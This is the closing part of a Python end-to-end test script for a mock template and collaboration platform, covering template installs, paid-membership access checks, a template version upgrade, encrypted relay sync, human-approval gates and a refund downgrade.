    h.assert_true(rc == 0 and env["ok"], f"free blank init failed: {env}")
    for req_rel in ("wpmmcc.json", "workspace.toml", "AGENTS.md", "standards/constitution.md"):
        h.assert_true((free_blank_dir / req_rel).is_file(), f"missing blank skeleton file: {req_rel}")
    rc, env = h.run_cli(["env", "status"], profile="mock-free", project_dir=free_blank_dir)
    h.assert_true(rc == 0 and env["ok"], f"free blank env status failed: {env}")
    rc, env = h.run_cli(["release", "preflight"], profile="mock-free", project_dir=free_blank_dir)
    h.assert_true(rc == 0 and env["ok"] and env["data"]["passed"] is True, f"free blank preflight failed: {env}")
    h.pass_check("Free user (0 login) created Blank project, checked env status & passed release preflight")

    # 3B: Zero-login Built-in Official Free WordPress CMS Template
    rc, cat_env = h.run_cli(["template", "official-list"], profile="mock-free")
    h.assert_true(rc == 0 and cat_env["ok"] and len(cat_env["data"]["templates"]) == 45, "expected 45 built-in official templates")
    free_wp_dir = h.tmp_root / "free-user-builtin-wp"
    rc, env = h.run_cli(
        [
            "template",
            "official-use",
            "--id",
            "official-web-wordpress-cms",
            "--dir",
            str(free_wp_dir),
            "--name",
            "My Official WP Site",
        ],
        profile="mock-free",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"free builtin wp failed: {env}")
    h.assert_true((free_wp_dir / "deploy/docker-compose.yml").is_file(), "missing wp docker-compose.yml")
    h.assert_true((free_wp_dir / ".template-lock.json").is_file(), "missing .template-lock.json")
    wp_wt = free_wp_dir / "workspace.toml"
    if wp_wt.is_file() and not (shutil.which("uv") or shutil.which("mise")):
        host_py_mm = f"{sys.version_info.major}.{sys.version_info.minor}"
        wp_wt.write_text(
            wp_wt.read_text(encoding="utf-8").replace('python = "3.12"', f'python = "{host_py_mm}"'),
            encoding="utf-8",
        )
    rc, env = h.run_cli(
        ["test", "run", "--target", "cms_check"], profile="mock-free", project_dir=free_wp_dir
    )
    h.assert_true(rc == 0 and env["ok"] and env["data"]["exit_code"] == 0, f"wp cms_check test run failed: {env}")
    h.pass_check("Free user (0 login) listed 45 official templates, instantiated WordPress CMS & ran offline cms_check")

    # 3C: Zero-login Cloud Catalog Filter & Cloud Official / Community Free Install
    rc, env = h.run_cli(
        [
            "cloud",
            "templates",
            "--api-base-url",
            h.cloud_url,
            "--project-type",
            "web",
            "--source",
            "official",
        ],
        profile="mock-free",
    )
    h.assert_true(rc == 0 and env["ok"], f"anon cloud official filter failed: {env}")
    off_items = env["data"]["templates"]
    off_ids = [t["id"] for t in off_items]
    h.assert_true(off_ids == [official_wp_id], f"expected only [{official_wp_id}], got {off_ids}")
    h.assert_true(
        off_items[0]["name"] == "官方免费 WordPress CMS 模板",
        f"expected UTF-8 decoded official template name, got: {off_items[0]['name']!r}",
    )

    rc, env = h.run_cli(
        ["cloud", "templates", "--api-base-url", h.cloud_url, "--project-type", "web"],
        profile="mock-free",
    )
    h.assert_true(rc == 0 and env["ok"], f"anon cloud web list failed: {env}")
    web_ids = [t["id"] for t in env["data"]["templates"]]
    h.assert_true(
        official_wp_id in web_ids
        and pub_resp["template_id"] in web_ids
        and paid1_id not in web_ids
        and paid2_id not in web_ids,
        f"anon web catalog leaked designated_paid or missed free templates: {web_ids}",
    )

    # Non-TTY L3 gate check
    free_cloud_wp_dir = h.tmp_root / "free-user-cloud-wp"
    rc, blocked_env = h.run_cli(
        [
            "cloud",
            "install-template",
            "--api-base-url",
            h.cloud_url,
            "--template-id",
            official_wp_id,
            "--dest",
            str(free_cloud_wp_dir),
            "--name",
            "Anon Cloud Official CMS",
        ],
        profile="mock-free",
        use_pty=False,
    )
    h.assert_true(
        rc != 0 and not blocked_env["ok"] and blocked_env["error"]["code"] == "AUTH_HUMAN_APPROVAL_REQUIRED",
        f"expected non-TTY L3 block, got: {blocked_env}",
    )

    # PTY Human L3 Install (still ZERO login!)
    rc, env = h.run_cli(
        [
            "cloud",
            "install-template",
            "--api-base-url",
            h.cloud_url,
            "--template-id",
            official_wp_id,
            "--dest",
            str(free_cloud_wp_dir),
            "--name",
            "Anon Cloud Official CMS",
        ],
        profile="mock-free",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"] and "v1.1.0" in (free_cloud_wp_dir / "AGENTS.md").read_text(), f"anon cloud install official failed: {env}")

    free_cloud_pub_dir = h.tmp_root / "free-user-cloud-pub"
    rc, env = h.run_cli(
        [
            "cloud",
            "install-template",
            "--api-base-url",
            h.cloud_url,
            "--template-id",
            pub_resp["template_id"],
            "--dest",
            str(free_cloud_pub_dir),
            "--name",
            "Anon Cloud Community Free",
        ],
        profile="mock-free",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"anon cloud install community free failed: {env}")
    rc, preflight_env = h.run_cli(["release", "preflight"], profile="mock-free", project_dir=free_cloud_pub_dir)
    h.assert_true(preflight_env["ok"] and preflight_env["data"]["passed"] is True, f"cloud installed preflight failed: {preflight_env}")
    h.pass_check("Anonymous user filtered the catalog and installed both free templates after L3 test approval")

    # 3D: Unpaid registered user blocked from paid creator/collab features
    st, unpaid_upload = http_json(
        f"{h.cloud_url}/v1/templates/upload",
        method="POST",
        token=free_tok,
        raw_body=pub_pkg.read_bytes(),
        headers={
            **validation_header(pub_evidence),
            "Content-Type": "application/octet-stream",
            "X-Template-Slug": "unpaid-try",
            "X-Template-Name": "Unpaid Try",
            "X-Template-Profile": "web",
            "X-Template-Visibility": "free_public",
            "X-Template-Version": "1.0.0",
        },
    )
    h.assert_true(
        st == 403 and "付费会员发布云端模板" in str(unpaid_upload),
        f"expected membership denial for a valid unpaid upload, got {st} {unpaid_upload}",
    )
    st, _ = http_json(f"{h.cloud_url}/v1/templates/{paid1_id}/acquire", method="POST", token=free_tok)
    h.assert_true(st == 403, f"expected 403 for unpaid designated_paid acquire, got {st}")
    st, _ = http_json(
        f"{h.cloud_url}/v1/templates/redeem",
        method="POST",
        token=free_tok,
        json_body={"code": invite_code},
    )
    h.assert_true(st == 403, f"expected 403 for unpaid invite redeem, got {st}")
    st, _ = http_json(
        f"{h.cloud_url}/v1/shared-projects",
        method="POST",
        token=free_tok,
        json_body={"name": "Free Should Fail"},
    )
    h.assert_true(st == 403, f"expected 403 for unpaid shared project create, got {st}")
    h.pass_check("Registered unpaid user strictly blocked (403) from uploading templates, paid templates, invite redeem & shared projects")

    # =========================================================================
    # Scenario 4: Paid Collaborator Invite, Install & Living Upgrade v1.0->1.1
    # =========================================================================
    log("\n[Scenario 4] Paid Collaborator Paid-Template Acquisition & Living Upgrade (v1.0.0 -> v1.1.0)")

    # Blocked before redeeming invite code
    st, _ = http_json(f"{h.cloud_url}/v1/templates/{paid2_id}/acquire", method="POST", token=collab_tok)
    h.assert_true(st == 403, f"expected 403 before invite redeem, got {st}")

    # Redeem invite code
    st, redeem_resp = http_json(
        f"{h.cloud_url}/v1/templates/redeem",
        method="POST",
        token=collab_tok,
        json_body={"code": invite_code},
    )
    h.assert_true(st == 200 and redeem_resp.get("template_id") == paid2_id, f"invite redeem failed: {st} {redeem_resp}")

    # CLI login as collaborator & install designated_paid template v1.0.0
    rc, env = h.run_cli(
        ["cloud", "login", "--api-url", h.cloud_url, "--email", "collab@mock.local", "--token", collab_tok],
        profile="mock-paid-collab",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"collab cloud login failed: {env}")

    rc, env = h.run_cli(["cloud", "templates", "--project-type", "web"], profile="mock-paid-collab")
    collab_tpl_ids = [t["id"] for t in env["data"]["templates"]]
    h.assert_true(paid1_id in collab_tpl_ids and paid2_id in collab_tpl_ids, f"collab missing granted templates: {collab_tpl_ids}")

    collab_pro_dir = h.tmp_root / "collab-paid-pro-app"
    rc, env = h.run_cli(
        [
            "cloud",
            "install-template",
            "--template-id",
            paid2_id,
            "--dest",
            str(collab_pro_dir),
            "--name",
            "Collab Paid Site",
        ],
        profile="mock-paid-collab",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"collab install designated_paid failed: {env}")

    # Collaborator adds custom business code
    custom_file = collab_pro_dir / "web/custom_business.html"
    custom_file.write_text("<h1>Collaborator Custom Business Logic</h1>\n", encoding="utf-8")

    # Creator upgrades template to v1.1.0 with updated scaffold AGENTS.md
    (paid_stage / "AGENTS.md").write_text("# AGENTS v1.1.0\nCreator upstream upgrade rule.\n", encoding="utf-8")
    paid_pkg_v11 = h.tmp_root / "paid-saas-pro-1.1.0.tplpkg"
    rc, env = h.run_cli(
        [
            "template",
            "pack",
            "--output",
            str(paid_pkg_v11),
            "--id",
            "paid-saas-pro",
            "--name",
            "Paid SaaS Pro Starter",
            "--version",
            "1.1.0",
            "--description",
            "Upgraded scaffold AGENTS.md",
        ],
        profile="mock-creator-packer",
        project_dir=paid_stage,
    )
    h.assert_true(rc == 0 and env["ok"], f"pack paid v1.1.0 failed: {env}")
    st, v11_resp = http_json(
        f"{h.cloud_url}/v1/templates/{paid2_id}/versions",
        method="POST",
        token=creator_tok,
        raw_body=paid_pkg_v11.read_bytes(),
        headers={
            **validation_header(h.evidence(paid_pkg_v11)),
            "Content-Type": "application/octet-stream",
            "X-Template-Version": "1.1.0",
            "X-Template-Changelog": "Scaffold v1.1.0",
            # PUB-07: designated_paid defaults to gray; living-upgrade scenario needs full promote.
            "X-Wpmmcc-Version-Rollout": "full",
        },
    )
    h.assert_true(
        st == 200
        and v11_resp.get("ok") is True
        and v11_resp.get("version") == "1.1.0"
        and v11_resp.get("latest_version") == "1.1.0",
        f"creator v1.1.0 publish failed: {st} {v11_resp}",
    )

    # Collaborator acquires v1.1.0 and runs living upgrade via CLI
    st, acq11 = http_json(f"{h.cloud_url}/v1/templates/{paid2_id}/acquire", method="POST", token=collab_tok)
    h.assert_true(st == 200 and acq11.get("version") == "1.1.0", f"acquire v1.1.0 failed: {st} {acq11}")
    dl_url = acq11["download_url"]
    if dl_url.startswith("/"):
        dl_url = f"{h.cloud_url}{dl_url}"
    dl_st, _, v11_downloaded_bytes = http_req(dl_url)
    h.assert_true(dl_st == 200 and len(v11_downloaded_bytes) > 0, f"cdn download v1.1.0 failed: {dl_st}")
    v11_local_path = h.tmp_root / "collab-downloaded-1.1.0.tplpkg"
    v11_local_path.write_bytes(v11_downloaded_bytes)

    rc, upg_env = h.run_cli(
        ["template", "upgrade", "--file", str(v11_local_path)],
        profile="mock-paid-collab",
        project_dir=collab_pro_dir,
        use_pty=True,
    )
    h.assert_true(rc == 0 and upg_env["ok"], f"living upgrade failed: {upg_env}")
    upg_data = upg_env["data"]
    h.assert_true(
        upg_data["from_version"] == "1.0.0"
        and upg_data["to_version"] == "1.1.0"
        and "AGENTS.md" in upg_data["updated_files"]
        and "web/custom_business.html" in upg_data["preserved_user_files"]
        and "CREATOR UPSTREAM".lower() in (collab_pro_dir / "AGENTS.md").read_text().lower()
        and custom_file.read_text() == "<h1>Collaborator Custom Business Logic</h1>\n",
        f"living upgrade invariant failed: {upg_data}",
    )
    h.pass_check("Paid collaborator redeemed invite code, installed v1.0.0, upgraded to v1.1.0 & preserved custom code")

    # =========================================================================
    # Scenario 5: Shared Project (100x5), Live Relay E2EE Sync, Metering, Assist, Refund
    # =========================================================================
    log("\n[Scenario 5] Shared Project, Live Relay E2EE Sync, Metering, Member Removal, Live Assist & Refund")

    st, sp_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects",
        method="POST",
        token=creator_tok,
        json_body={"name": "Shared E2EE Site"},
    )
    h.assert_true(st == 200 and sp_resp.get("max_members") == 5, f"create shared project failed: {st} {sp_resp}")
    shr_id = sp_resp["shared_project_id"]

    # K29: Direct POST /members MUST return 410 Gone; invitations are opaque (anti-enumeration) and require invitee consent
    st_gone, gone_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/members",
        method="POST",
        token=creator_tok,
        json_body={"email_or_id": "collab@mock.local"},
    )
    h.assert_true(
        st_gone == 410 and gone_resp.get("code") == "DIRECT_ADD_DEPRECATED",
        f"K29 expected 410 DIRECT_ADD_DEPRECATED for direct POST /members, got {st_gone} {gone_resp}",
    )

    # Inviting free user returns opaque 200 (anti-enumeration) while free user's inbox receives 0 invitations
    st, free_inv_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/invitations",
        method="POST",
        token=creator_tok,
        json_body={"email_or_id": "free@mock.local"},
    )
    h.assert_true(
        st == 200 and free_inv_resp.get("ok") and free_inv_resp.get("accepted") is True,
        f"expected opaque 200 inviting free user, got {st} {free_inv_resp}",
    )
    st_fi, free_inbox = http_json(f"{h.cloud_url}/v1/shared-projects/invitations", token=free_tok)
    h.assert_true(
        st_fi == 200 and len(free_inbox.get("invitations", [])) == 0,
        f"unpaid user must receive 0 invitations, got {st_fi} {free_inbox}",
    )

    # Inviting paid collaborator delivers pending invitation to collaborator's inbox; collaborator explicitly accepts
    st, inv_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/invitations",
        method="POST",
        token=creator_tok,
        json_body={"email_or_id": "collab@mock.local"},
    )
    h.assert_true(
        st == 200 and inv_resp.get("ok") and inv_resp.get("accepted") is True,
        f"invite collab failed: {st} {inv_resp}",
    )
    st_ci, collab_inbox = http_json(f"{h.cloud_url}/v1/shared-projects/invitations", token=collab_tok)
    h.assert_true(st_ci == 200, f"list collab invitations failed: {st_ci} {collab_inbox}")
    pending_inv = next(
        (i for i in collab_inbox.get("invitations", []) if i.get("shared_project_id") == shr_id and i.get("status") == "pending"),
        None,
    )
    h.assert_true(pending_inv is not None, f"pending invitation for {shr_id} missing in collab inbox: {collab_inbox}")
    st_acc, acc_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/invitations/{pending_inv['invitation_id']}/accept",
        method="POST",
        token=collab_tok,
    )
    h.assert_true(
        st_acc == 200 and acc_resp.get("member_user_id") == collab_uid,
        f"accept collab invitation failed: {st_acc} {acc_resp}",
    )

    st, mem_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/members", token=collab_tok
    )
    h.assert_true(st == 200 and len(mem_resp.get("members", [])) == 2, f"expected 2 members: {mem_resp}")
    h.pass_check("Shared project (100x5) enforced K29 (POST /members=410, opaque free invite=0 inbox, paid invite+accept -> 2 members)")

    # Prepare Creator sender & Collaborator receiver workspaces
    sender_dir = h.tmp_root / "sync-sender"
    receiver_dir = h.tmp_root / "sync-receiver"
    for prof, d, nm in [
        ("mock-paid-creator", sender_dir, "Sender Sync App"),
        ("mock-paid-collab", receiver_dir, "Receiver Sync App"),
    ]:
        rc, env = h.run_cli(
            ["init", "--dir", str(d), "--name", nm, "--project-type", "web"],
            profile=prof,
        )
        h.assert_true(rc == 0 and env["ok"], f"init sync dir {nm} failed: {env}")

    (sender_dir / "src").mkdir(parents=True, exist_ok=True)
    (sender_dir / "src/shared_note.txt").write_bytes(b"line1\r\nline2\r\nhello-e2ee\r\n")
    (sender_dir / ".env").write_text("LOCAL_SECRET=creator_only_do_not_leak\n", encoding="utf-8")
    (receiver_dir / ".env").write_text("LOCAL_SECRET=collab_keep_me\n", encoding="utf-8")

    # Creator CLI login & p2p push through live wpmmcc-relay-server
    rc, env = h.run_cli(
        ["cloud", "login", "--api-url", h.cloud_url, "--email", "creator@mock.local", "--token", creator_tok],
        profile="mock-paid-creator",
        use_pty=True,
    )
    h.assert_true(rc == 0 and env["ok"], f"creator cloud login failed: {env}")

    e2ee_key_b64 = base64.b64encode(
        hashlib.sha256(f"local-mock-e2ee-{shr_id}".encode("utf-8")).digest()
    ).decode("ascii")

    rc, push_env = h.run_cli(
        [
            "p2p",
            "push",
            "--shared-project-id",
            shr_id,
            "--relay-url",
            h.relay_url,
            "--e2ee-key",
            e2ee_key_b64,
        ],
        profile="mock-paid-creator",
        project_dir=sender_dir,
    )
    h.assert_true(rc == 0 and push_env["ok"], f"p2p push failed: {push_env}")
    push_data = push_env["data"]
    transfer_id = push_data["transfer_id"]
    total_chunks = push_data["chunk_count"]
    expected_blake3 = push_data["bundle_blake3"]
    h.assert_true(
        total_chunks >= 1
        and len(expected_blake3) >= 32
        and push_data.get("e2ee_encrypted") is True
        and push_data.get("signature_verified") is True,
        f"bad push report: {push_data}",
    )

    # Collaborator dry-run diff pull (p2p.net.pull is registered L3HumanOnly)
    rc, diff_env = h.run_cli(
        [
            "p2p",
            "pull",
            "--shared-project-id",
            shr_id,
            "--relay-url",
            h.relay_url,
            "--transfer-id",
            transfer_id,
            "--total-chunks",
            str(total_chunks),
            "--expected-blake3",
            expected_blake3,
            "--e2ee-key",
            e2ee_key_b64,
        ],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
        use_pty=True,
    )
    h.assert_true(
        rc == 0
        and diff_env["ok"]
        and diff_env["data"]["applied"] is False
        and diff_env["data"]["diff"]["added_count"] >= 1
        and diff_env["data"].get("e2ee_encrypted") is True
        and diff_env["data"].get("signature_verified") is True,
        f"p2p dry-run pull failed: {diff_env}",
    )

    # Non-TTY pull --apply blocked by L3 gate
    rc, pull_blk = h.run_cli(
        [
            "p2p",
            "pull",
            "--shared-project-id",
            shr_id,
            "--relay-url",
            h.relay_url,
            "--transfer-id",
            transfer_id,
            "--total-chunks",
            str(total_chunks),
            "--expected-blake3",
            expected_blake3,
            "--e2ee-key",
            e2ee_key_b64,
            "--apply",
        ],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
        use_pty=False,
    )
    h.assert_true(
        rc != 0 and not pull_blk["ok"] and pull_blk["error"]["code"] == "AUTH_HUMAN_APPROVAL_REQUIRED",
        f"expected L3 block on non-TTY p2p pull --apply: {pull_blk}",
    )

    # PTY Human L3 pull --apply
    rc, pull_env = h.run_cli(
        [
            "p2p",
            "pull",
            "--shared-project-id",
            shr_id,
            "--relay-url",
            h.relay_url,
            "--transfer-id",
            transfer_id,
            "--total-chunks",
            str(total_chunks),
            "--expected-blake3",
            expected_blake3,
            "--e2ee-key",
            e2ee_key_b64,
            "--apply",
        ],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
        use_pty=True,
    )
    h.assert_true(
        rc == 0
        and pull_env["ok"]
        and pull_env["data"]["applied"] is True
        and pull_env["data"].get("e2ee_encrypted") is True
        and pull_env["data"].get("signature_verified") is True,
        f"p2p pull --apply failed: {pull_env}",
    )
    arrived = (receiver_dir / "src/shared_note.txt").read_bytes()
    h.assert_true(arrived == b"line1\nline2\nhello-e2ee\n", f"expected LF-normalized content, got {arrived!r}")
    h.assert_true(
        (receiver_dir / ".env").read_text(encoding="utf-8") == "LOCAL_SECRET=collab_keep_me\n",
        ".env protection failed on P2P pull",
    )
    h.assert_true(
        bool(pull_env["data"]["apply_report"]["safety_checkpoint_id"]),
        "missing safety checkpoint before P2P apply",
    )
    h.pass_check("Live E2EE Relay chunk sync pushed/pulled cleanly with LF norm, .env shield & pre-apply shadow checkpoint")

    # Flush any remaining pending relay metering to cloud-api and verify exact quota deductions.
    # Relay ops endpoints require X-Relay-Ops-Token (defaults to internal_hmac_secret when WPMMCC_RELAY_OPS_TOKEN unset).
    st_unauth, _ = http_json(f"{h.relay_url}/v1/relay/flush", method="POST")
    h.assert_true(st_unauth == 401, f"expected 401 on unauthenticated relay flush, got {st_unauth}")
    st, flush_resp = http_json(
        f"{h.relay_url}/v1/relay/flush",
        method="POST",
        headers={"X-Relay-Ops-Token": INTERNAL_HMAC_SECRET},
    )
    h.assert_true(st == 200 and flush_resp.get("ok") is True, f"relay flush failed: {flush_resp}")

    for label, tok in [("creator", creator_tok), ("collab", collab_tok)]:
        st, me = http_json(f"{h.cloud_url}/v1/me", token=tok)
        h.assert_true(
            st == 200
            and me["relay_total_used_bytes"] > 0
            and me["relay_remaining_bytes"] == ONE_TB_BYTES - me["relay_total_used_bytes"],
            f"relay metering mismatch for {label}: {me}",
        )
    h.pass_check("Relay metering flush deducted exact transfer bytes from both Creator & Collaborator 1TB quotas")

    # Live Assist L3 approval gate
    rc, assist_prop = h.run_cli(
        [
            "p2p",
            "assist-propose",
            "--peer",
            "nd_helper_mock",
            "--tier",
            "controlled-assist",
            "--summary",
            "Verify compose config",
            "--cmd",
            "echo ok",
        ],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
    )
    h.assert_true(rc == 0 and assist_prop["ok"], f"assist-propose failed: {assist_prop}")
    req_id = assist_prop["data"]["request_id"]
    rc, assist_blk = h.run_cli(
        ["p2p", "assist-approve", "--id", req_id, "--approved"],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
        use_pty=False,
    )
    h.assert_true(
        rc != 0 and assist_blk["error"]["code"] == "AUTH_HUMAN_APPROVAL_REQUIRED",
        f"expected L3 block on non-TTY assist-approve: {assist_blk}",
    )
    rc, assist_ok = h.run_cli(
        ["p2p", "assist-approve", "--id", req_id, "--approved"],
        profile="mock-paid-collab",
        project_dir=receiver_dir,
        use_pty=True,
    )
    h.assert_true(
        rc == 0 and assist_ok["ok"] and assist_ok["data"]["status"] == "approved_by_human",
        f"PTY assist-approve failed: {assist_ok}",
    )

    # Creator removes Collaborator from Shared Project
    st, rem_resp = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/members/{collab_uid}",
        method="DELETE",
        token=creator_tok,
    )
    h.assert_true(st == 200 and rem_resp.get("removed_user_id") == collab_uid, f"remove member failed: {st} {rem_resp}")
    st, mem_after = http_json(f"{h.cloud_url}/v1/shared-projects/{shr_id}/members", token=creator_tok)
    h.assert_true(st == 200 and len(mem_after.get("members", [])) == 1, f"expected 1 member after removal: {mem_after}")
    st, _ = http_json(
        f"{h.cloud_url}/v1/shared-projects/{shr_id}/rendezvous",
        method="POST",
        token=collab_tok,
        json_body={"node_id": "nd_removed", "direct_addrs": []},
    )
    h.assert_true(st in (401, 403), f"expected 401/403 for removed member rendezvous, got {st}")

    # Admin refunds Collaborator $15 membership order -> membership immediately downgraded
    st, ref_resp = http_json(
        f"{h.cloud_url}/v1/admin/orders/{collab_order_id}/refund",
        method="POST",
        headers=admin_hdrs,
        json_body={"reason": "E2E mock refund verification"},
    )
    h.assert_true(st == 200 and ref_resp.get("status") == "refunded", f"refund failed: {st} {ref_resp}")
    st, me_collab_after = http_json(f"{h.cloud_url}/v1/me", token=collab_tok)
    h.assert_true(st == 200 and me_collab_after.get("is_paid_member") is False, f"expected downgraded membership: {me_collab_after}")
    st, _ = http_json(
        f"{h.cloud_url}/v1/shared-projects",
        method="POST",
        token=collab_tok,
        json_body={"name": "After Refund Fail"},
    )
    h.assert_true(st == 403, f"expected 403 creating shared project after refund, got {st}")
    h.pass_check("Live Assist L3 gated, Collaborator removed cleanly, and Admin refund downgraded membership immediately")


def main() -> int:
    parser = argparse.ArgumentParser(description="Run live local multi-role mock E2E verification")
    parser.add_argument(
        "--no-build",
        "--skip-build",
        dest="no_build",
        action="store_true",
        help="Skip cargo build --bins step",
    )
    parser.add_argument("--keep", action="store_true", help="Keep temporary test directories after exit")
    parser.add_argument(
        "--database-url",
        default=None,
        help="Optional PostgreSQL connection URL forwarded to wpmmcc-cloud-api",
    )
    args = parser.parse_args()

    if not args.no_build:
        log("[INFO] Building wpmmcc-cloud-api, wpmmcc-relay-server, wpmmcc-dev, and wpmmcc-desktop binaries...")
        subprocess.run(
            [
                "cargo",
                "build",
                "--bins",
                "-p",
                "wpmmcc-cloud-api",
                "-p",
                "wpmmcc-relay-server",
                "-p",
                "wpmmcc-app-cli",
                "-p",
                "wpmmcc-desktop",
            ],
            cwd=ROOT,
            check=True,
        )

    target_dir = ROOT / "target" / "debug"
    harness = LocalMockHarness(
        target_dir=target_dir,
        keep_temp=args.keep,
        database_url=args.database_url,
    )
    try:
        harness.start_servers()
        run_all_scenarios(harness)
        log(f"\nALL 5 LIVE MOCK E2E SCENARIOS PASSED ({harness.checks_passed} verification checkpoints OK)!")
        return 0
    finally:
        harness.stop_servers()


if __name__ == "__main__":
    sys.exit(main())
